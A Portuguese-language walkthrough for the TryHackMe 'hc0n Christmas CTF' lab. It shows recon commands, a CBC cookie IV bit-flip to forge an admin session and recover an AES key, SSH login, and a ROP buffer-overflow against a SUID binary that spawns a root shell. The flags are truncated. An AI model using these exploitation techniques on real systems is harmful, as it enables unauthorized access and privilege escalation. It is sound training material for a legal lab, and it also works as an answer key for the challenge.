# hc0n Christmas CTF

Sala: [hc0n Christmas CTF](https://tryhackme.com/room/hc0nchristmasctf) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie somente a **Lab Machine** e use a Kali local conectada à VPN do TryHackMe. Aguarde a máquina concluir a inicialização e substitua o IP abaixo pelo mostrado na sala. A enumeração da instância analisada encontrou SSH, a aplicação web e um segundo serviço HTTP:

Execute os comandos que usam `scripts/...` a partir do diretório deste guia no checkout do repositório.

```bash
HC0N_IP='<IP_DA_LAB_MACHINE>'
nmap -sC -sV -p22,80,8080 "$HC0N_IP"
```

## Tarefa 1, pergunta 1 - What is the user flag?

### Obter a chave e as partes da credencial

1. Consulte a página inicial, `robots.txt` e os diretórios indicados na aplicação. `robots.txt` informa o nome da conta administrativa do site e aponta para `iv.png`. A imagem contém runas do alfabeto usado no quebra-cabeça Cicada 3301; transliteradas, elas formam uma IV ASCII de 16 caracteres para AES-CBC.

   ```bash
   curl -fsS "http://$HC0N_IP/robots.txt"
   curl -fsS -o iv.png "http://$HC0N_IP/iv.png"
   curl -fsS "http://$HC0N_IP/admin/"
   curl -fsS "http://$HC0N_IP/hide-folders/"
   ```

   A transliteração da imagem da instância testada resulta em `THEIVFORINGEOAEY`. Confira a imagem do seu alvo antes de usar a IV.

2. Em `/hide-folders/1/`, a resposta muda conforme o método HTTP. O método `OPTIONS` revela a primeira parte da senha SSH. Em `/hide-folders/2/`, baixe o executável `hola`. A comparação de usuário e senha em `main` fornece a segunda parte; execute o arquivo com esses valores para conferir a mensagem de sucesso. Concatene as duas partes, sem separador.

   ```bash
   curl -i -X OPTIONS "http://$HC0N_IP/hide-folders/1/"
   curl -fsS -o hola "http://$HC0N_IP/hide-folders/2/hola"
   file hola
   strings -a -n 4 hola | grep -A3 -B2 'stuxnet'
   objdump -d -M intel hola | sed -n '/<main>:/,/^$/p'
   chmod +x hola
   printf 'stuxnet\n<SEGUNDA_PARTE>\n' | ./hola
   ```

3. Para obter a chave AES, registre uma conta cujo nome tenha **o mesmo comprimento e sufixo** do administrador, alterando só os três primeiros caracteres. O cookie `hcon` começa por um IV de oito bytes e codifica `user=<nome>`. Nesse primeiro bloco, o nome ocupa os bytes 5–7. Ao aplicar XOR nesses três bytes do IV, o servidor decifra o cookie como se pertencesse ao administrador. O script faz o registro, calcula a alteração e lê a chave na página inicial autenticada:

   ```bash
   python3 scripts/hc0n_cookie_forge.py "$HC0N_IP"
   ```

   Ele requer `requests` (`sudo apt-get install python3-requests`, se necessário) e imprime apenas a chave recuperada, sem gravar a senha da conta temporária. Esse atalho evita milhares de requisições de um ataque de oráculo de padding.

4. O serviço da porta 8080 entrega um texto cifrado em Base64. Decodifique-o com a chave da etapa anterior e a IV transliterada da imagem. A mensagem resultante indica o nome do usuário SSH:

   ```bash
   HC0N_KEY="$(python3 scripts/hc0n_cookie_forge.py "$HC0N_IP")"
   HC0N_CIPHER="$(curl -fsS "http://$HC0N_IP:8080/")"
   HC0N_KEY="$HC0N_KEY" HC0N_CIPHER="$HC0N_CIPHER" python3 - <<'PY'
   import base64
   import os
   from Crypto.Cipher import AES
   from Crypto.Util.Padding import unpad

   key = os.environ['HC0N_KEY'].encode()
   iv = b'THEIVFORINGEOAEY'
   ciphertext = base64.b64decode(os.environ['HC0N_CIPHER'])
   print(unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext), 16).decode())
   PY
   ```

   Se o módulo `Crypto` não estiver disponível, instale `python3-pycryptodome` na Kali. Guarde o usuário e a senha somente durante a sala e remova as variáveis ao terminar.

5. Entre por SSH com o usuário revelado na mensagem e a senha formada pelas duas partes. Leia `user.txt` no diretório pessoal e envie a primeira resposta à sala:

   ```bash
   HC0N_SSH_USER='<USUARIO_REVELADO>'
   ssh "$HC0N_SSH_USER@$HC0N_IP"
   cat ~/user.txt
   ```

Resposta: `thm{hc0...}`

## Tarefa 1, pergunta 2 - What is the root flag?

No diretório do usuário, `hc0n` tem SUID de root. A função `main` chama `setuid(0)` e lê até `0x400` bytes com `fgets` num buffer de `0x30` bytes. Há 56 bytes até o endereço de retorno: 48 do buffer e oito do RBP salvo. Copie o binário para a Kali e confirme a arquitetura, a ausência de PIE, os gadgets e a string `/bin/sh` antes de usar o auxiliar:

```bash
ls -l ~/hc0n
# Na Kali:
scp "$HC0N_SSH_USER@$HC0N_IP:/home/$HC0N_SSH_USER/hc0n" ./hc0n
readelf -h ./hc0n | grep Type
objdump -d -M intel ./hc0n | sed -n '/<main>:/,/^$/p'
objdump -d -M intel ./hc0n | grep -A3 -E '<entree_[1-5]>:'
strings -tx ./hc0n | grep '/bin/sh'
```

Na instância analisada, os gadgets `pop rax`, `pop rdi`, `pop rsi`, `pop rdx` e `syscall` estão no próprio executável, com endereços fixos. O [script ROP](scripts/hc0n_root_rop.py) preenche os 56 bytes, coloca `59` em `rax` (syscall `execve`) e passa o endereço de `/bin/sh` em `rdi`, com `rsi` e `rdx` nulos. Confira no seu binário os endereços definidos no script caso o executável da sala mude.

O script espera alguns segundos entre enviar o payload e o comando. Essa pausa evita que `fgets` leia antecipadamente os bytes destinados ao novo shell. Informe a senha SSH de modo temporário à ferramenta `sshpass`; ela não aparecerá no histórico do shell:

```bash
read -rsp 'Senha SSH: ' HC0N_SSH_PASS; echo
export SSHPASS="$HC0N_SSH_PASS"
python3 scripts/hc0n_root_rop.py --command 'id; cat /root/root.txt' |
  sshpass -e ssh -T "$HC0N_SSH_USER@$HC0N_IP" "/home/$HC0N_SSH_USER/hc0n"
unset HC0N_SSH_PASS SSHPASS HC0N_KEY HC0N_CIPHER
```

Confirme `uid=0(root)` antes de usar a segunda resposta. Após a conclusão, encerre a Lab Machine.

Resposta: `thm{3xp...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [hc0n_cookie_forge.py](scripts/hc0n_cookie_forge.py) | Registra uma conta temporária, altera o IV do cookie CBC e extrai a chave AES da página administrativa. |
| [hc0n_root_rop.py](scripts/hc0n_root_rop.py) | Constrói o payload ROP do binário SUID e envia um comando ao shell root após a troca de processo. |
